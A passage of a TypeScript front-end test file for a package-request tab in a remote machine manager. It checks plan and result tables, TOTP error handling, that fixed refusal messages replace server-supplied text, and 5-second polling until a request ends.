		expect(within(detail).getByText('1 install step; sudo asks for a password at the machine')).toBeInTheDocument()
		const plan = within(detail).getByRole('table', { name: 'Plan summary' })
		expect(within(plan).getAllByRole('row')).toHaveLength(4)
		const git = within(plan).getByRole('row', { name: /^git / })
		expect(within(git).getByText('Will install')).toBeInTheDocument()
		expect(within(git).getByText('apt')).toBeInTheDocument()
		expect(within(git).getByText('sudo')).toBeInTheDocument()
		const ripgrep = within(plan).getByRole('row', { name: /^ripgrep / })
		expect(within(ripgrep).getByText('Already present')).toBeInTheDocument()
		expect(within(ripgrep).queryByText('sudo')).not.toBeInTheDocument()
		const neovim = within(plan).getByRole('row', { name: /^neovim / })
		expect(within(neovim).getByText(contentPhaseF.needsPerson.other)).toBeInTheDocument()
		expect(plan.textContent).not.toMatch(/apt-get|install -y|sudo apt/)
	})

	it('shows the result of a run, and the elevated-terminal way out for a choco item', async () => {
		const finished = request({ state: 'finished', reason: 'needs_person', approved: true, plan: windowsPlan, result: windowsResult })
		routes({ [LIST]: () => jsonResponse(listAnswer(finished)), [getOne(REQ_A)]: () => jsonResponse(finished) })
		renderTab()
		const detail = await openDetails(REQ_A)

		expect(within(detail).getByText(contentPhaseF.reasons.needs_person)).toBeInTheDocument()
		const result = within(detail).getByRole('table', { name: 'Result summary' })
		expect(within(detail).getByText('Exit code 3')).toBeInTheDocument()
		expect(within(detail).getByText('Open a new shell on that machine to use what was installed.')).toBeInTheDocument()
		expect(within(within(result).getByRole('row', { name: /^git / })).getByText('Installed')).toBeInTheDocument()
		const choco = 'choco needs an elevated terminal, and requests never run elevated: run `envmgr packages install` in an elevated terminal on that machine.'
		expect(within(within(result).getByRole('row', { name: /^sysinternals / })).getByText(choco)).toBeInTheDocument()
		const plan = within(detail).getByRole('table', { name: 'Plan summary' })
		expect(within(within(plan).getByRole('row', { name: /^sysinternals / })).getByText(choco)).toBeInTheDocument()
		expect(within(plan).queryByText('sudo')).not.toBeInTheDocument()
	})
})

describe('PackagesTab errors', () => {
	afterEach(() => {
		vi.restoreAllMocks()
	})

	async function formWithChoice(): Promise<HTMLElement> {
		const dialog = await openForm()
		fireEvent.click(within(dialog).getByRole('checkbox', { name: 'base (4 packages)' }))
		return dialog
	}

	function submitWith(dialog: HTMLElement, code = '123456') {
		typeCode(dialog, code)
		fireEvent.click(within(dialog).getByRole('button', { name: 'Ask the machine' }))
	}

	it('keeps a wrong TOTP code on create a form error, not a logout', async () => {
		const location = stubLocation()
		routes({ [CREATE]: () => jsonResponse({ error: 'invalid TOTP code' }, 401) })
		renderTab()
		const dialog = await formWithChoice()
		submitWith(dialog)

		expect(await within(dialog).findByText(content.totp.invalid)).toBeInTheDocument()
		expect(location.href).toBe('')
		expect(screen.getByRole('dialog')).toBeInTheDocument()
		expect(within(dialog).getByLabelText('TOTP Code')).toHaveValue('')
		expect(within(dialog).getByRole('checkbox', { name: 'base (4 packages)' })).toBeChecked()
	})

	it('shows the lockout of the TOTP re-check on send', async () => {
		const location = stubLocation()
		routes({
			[LIST]: () => jsonResponse(listAnswer(heldRequest)),
			[getOne(REQ_B)]: () => jsonResponse(heldRequest),
			[sendTo(REQ_B)]: () => jsonResponse({ error: 'invalid TOTP code' }, 429),
		})
		renderTab()
		const detail = await openDetails(REQ_B)
		typeCode(detail)
		fireEvent.click(within(detail).getByRole('button', { name: 'Send to the machine' }))

		expect(await within(detail).findByText(content.totp.lockedOut)).toBeInTheDocument()
		expect(location.href).toBe('')
		expect(activeStep()).toBe('Held')
	})

	it('shows the fixed text of every refusal code, never the text that came with it', async () => {
		const refusals: [number, string][] = [
			[409, 'offline'],
			[409, 'busy'],
			[409, 'planner_busy'],
			[409, 'privileged'],
			[409, 'request_open'],
			[409, 'drafts_full'],
			[409, 'not_held'],
			[409, 'running'],
			[409, 'request_final'],
			[409, 'packages_unavailable'],
			[409, 'unknown_operation'],
			[409, 'unknown_group'],
			[409, 'unknown_package'],
			[409, 'no_package_file'],
			[409, 'file_invalid'],
			[409, 'needs_review'],
			[409, 'plan_too_large'],
			[403, 'not_granted'],
			[403, 'read_only'],
			[404, 'not_found'],
			[429, 'rate_limited'],
			[502, 'invalid_answer'],
			[501, 'not_implemented'],
		]
		let next = refusals[0]
		routes({ [CREATE]: () => jsonResponse(errorBody(next[1]), next[0]) })
		renderTab()
		const dialog = await formWithChoice()

		for (const refusal of refusals) {
			next = refusal
			const code = refusal[1]
			submitWith(dialog)
			expect(await within(dialog).findByText(contentPhaseF.codes[code as keyof typeof contentPhaseF.codes]), code).toBeInTheDocument()
			expect(screen.queryByText(new RegExp(HUB_TEXT)), code).not.toBeInTheDocument()
		}
		expect(callsTo(CREATE)).toHaveLength(refusals.length)
		expect(new Set(keysSent(CREATE)).size).toBe(refusals.length)
	}, SLOW)

	it('shows the texts of a request the machine did not take or did not answer', async () => {
		let code = 'not_delivered'
		routes({ [CREATE]: () => jsonResponse(errorBody(code), 504) })
		renderTab()
		const dialog = await formWithChoice()

		submitWith(dialog)
		expect(await within(dialog).findByText('The machine did not take the request in time; nothing was stored there.')).toBeInTheDocument()
		code = 'timeout'
		submitWith(dialog)
		expect(await within(dialog).findByText('The machine did not answer in time; the request may have reached it, and its state shows here when it reports.')).toBeInTheDocument()
		expect(screen.queryByText(new RegExp(HUB_TEXT))).not.toBeInTheDocument()
	})

	it('says a timed-out options load made no request', async () => {
		routes({ [OPTIONS]: () => jsonResponse(errorBody('timeout'), 504) })
		renderTab()
		const dialog = await openRefusedForm('The machine did not answer in time.')
		expect(within(dialog).queryByText(/the request may have/)).not.toBeInTheDocument()
		expect(screen.queryByText(new RegExp(HUB_TEXT))).not.toBeInTheDocument()
	})

	it('names the package the catalog lacks', async () => {
		routes({ [CREATE]: () => jsonResponse(errorBody('unknown_package', { name: 'jq' }), 409) })
		renderTab()
		const dialog = await openForm()
		fireEvent.click(within(dialog).getByRole('tab', { name: CATALOG_TAB }))
		fireEvent.click(within(dialog).getByRole('checkbox', { name: 'jq' }))
		submitWith(dialog)

		expect(await within(dialog).findByText("The machine's built-in catalog has no package named jq.")).toBeInTheDocument()
	})

	it('never shows the text of a code it does not know', async () => {
		routes({ [CREATE]: () => jsonResponse({ error: `${HUB_TEXT} C:\\Users\\x\\packages.yaml`, code: 'quota_exceeded' }, 409) })
		renderTab()
		const dialog = await formWithChoice()
		submitWith(dialog)

		expect(await within(dialog).findByText('The request failed (quota_exceeded).')).toBeInTheDocument()
		expect(screen.queryByText(new RegExp(HUB_TEXT))).not.toBeInTheDocument()
		expect(document.body.textContent).not.toContain('packages.yaml')
	})

	it('shows the fixed text of a refused send and a refused cancel', async () => {
		routes({
			[LIST]: () => jsonResponse(listAnswer(heldRequest)),
			[getOne(REQ_B)]: () => jsonResponse(heldRequest),
			[sendTo(REQ_B)]: () => jsonResponse(errorBody('request_open'), 409),
			[cancelOf(REQ_B)]: () => jsonResponse(errorBody('not_found'), 404),
		})
		renderTab()
		const detail = await openDetails(REQ_B)
		typeCode(detail)
		fireEvent.click(within(detail).getByRole('button', { name: 'Send to the machine' }))
		expect(await within(detail).findByText(contentPhaseF.codes.request_open)).toBeInTheDocument()

		fireEvent.click(within(detail).getByRole('button', { name: 'Cancel request' }))
		expect(await within(detail).findByText(contentPhaseF.codes.not_found)).toBeInTheDocument()
		expect(screen.queryByText(new RegExp(HUB_TEXT))).not.toBeInTheDocument()
	})

	it('shows its own line when the parent does not answer the list', async () => {
		routeFetch({ [LIST]: () => Promise.reject(new TypeError('Failed to fetch')) })
		renderTab()

		expect(await screen.findByText(contentPhaseF.noAnswer)).toBeInTheDocument()
		expect(button('New request')).toBeDisabled()
	})
})

describe('PackagesTab polling', () => {
	beforeEach(() => {
		// Only the poll timer is fake: the queries of Testing Library keep
		// their own timers.
		vi.useFakeTimers({ toFake: ['setInterval', 'clearInterval'] })
		vi.spyOn(document, 'visibilityState', 'get').mockReturnValue('visible')
	})

	afterEach(() => {
		vi.useRealTimers()
		vi.restoreAllMocks()
	})

	async function advance(ms: number) {
		await act(async () => {
			vi.advanceTimersByTime(ms)
		})
	}

	it('reads the list and the open request again every 5 seconds, until the request has ended', async () => {
		let current = request()
		routes({ [LIST]: () => jsonResponse(listAnswer(current)), [getOne(REQ_A)]: () => jsonResponse(current) })
		renderTab()
		const detail = await openDetails(REQ_A)
		const reads = () => [callsTo(LIST).length, callsTo(getOne(REQ_A)).length]
		const before = reads()

		await advance(PACKAGES_POLL_MS - 1)
		expect(reads()).toEqual(before)
		await advance(1)
		expect(reads()).toEqual([before[0] + 1, before[1] + 1])
		await advance(PACKAGES_POLL_MS)
		expect(reads()).toEqual([before[0] + 2, before[1] + 2])

		// The machine reports the end: the next poll shows it, and then the
		// tab stops asking.
		current = request({ state: 'finished', approved: true, result: windowsResult })
		await advance(PACKAGES_POLL_MS)
		expect(await within(detail).findByText('Finished.')).toBeInTheDocument()
		await waitFor(() => {
			expect(screen.queryByText(/A package request is open/)).not.toBeInTheDocument()
		})
		const ended = reads()
		await advance(PACKAGES_POLL_MS * 3)
		expect(reads()).toEqual(ended)
	})

	it('does not poll while no request is open', async () => {
		routes({ [LIST]: () => jsonResponse(listAnswer(heldRequest, request({ id: REQ_C, state: 'finished', approved: true }))) })
		renderTab()
		await listShown()
		const lists = callsTo(LIST).length

		await advance(PACKAGES_POLL_MS * 3)
		expect(callsTo(LIST)).toHaveLength(lists)
	})
})
